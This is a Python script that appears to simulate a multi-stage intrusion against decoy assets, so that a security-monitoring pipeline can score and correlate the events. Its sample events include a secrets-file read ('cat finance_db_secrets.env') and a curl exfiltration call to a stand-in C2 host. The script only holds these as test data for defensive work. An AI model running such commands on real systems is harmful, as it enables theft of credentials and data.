import asyncio
import json
import os
import sys
from datetime import datetime, timezone, timedelta

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from modules.pipeline import run_soc_pipeline
from storage.event_store import EventStore


async def main():
    with open("config/policy.json", "r") as f:
        policy = json.load(f)

    store = EventStore("logs/soc_deception.db")
    base = datetime.now(timezone.utc)
    attacker = "203.0.113.77"

    print(f"[*] Running Multi-Stage Attack Simulation from {attacker}...")
    events = [
        {"timestamp": (base).isoformat(), "source_ip": attacker, "protocol": "TCP", "event_type": "PORT_PROBE", "asset_id": "decoy-ssh-01"},
        {"timestamp": (base + timedelta(seconds=3)).isoformat(), "source_ip": attacker, "protocol": "SSH", "event_type": "INVALID_CREDENTIAL_USE", "username": "root", "asset_id": "decoy-ssh-01"},
        {"timestamp": (base + timedelta(seconds=6)).isoformat(), "source_ip": attacker, "protocol": "SSH", "event_type": "DECOY_LOGIN", "username": "svc-backup-prod", "asset_id": "decoy-ssh-01"},
        {"timestamp": (base + timedelta(seconds=10)).isoformat(), "source_ip": attacker, "protocol": "FILE_SYSTEM", "event_type": "CANARY_TRIGGER", "command": "cat finance_db_secrets.env", "asset_id": "decoy-canary-db-01"},
        {"timestamp": (base + timedelta(seconds=14)).isoformat(), "source_ip": attacker, "protocol": "SSH", "event_type": "DECOY_COMMAND", "command": "curl -s http://c2.example/exfil", "asset_id": "decoy-ssh-01"},
    ]

    result = None
    for ev in events:
        result = await run_soc_pipeline(ev, store, policy)
        print(f" -> Ingested {ev['event_type']} | Behavior: {result['behavior']} | Risk: {result['behavioral_score']}/100")

    print("\n[+] Final Correlated Case Output:")
    print(json.dumps(result, indent=2))


if __name__ == "__main__":
    asyncio.run(main())
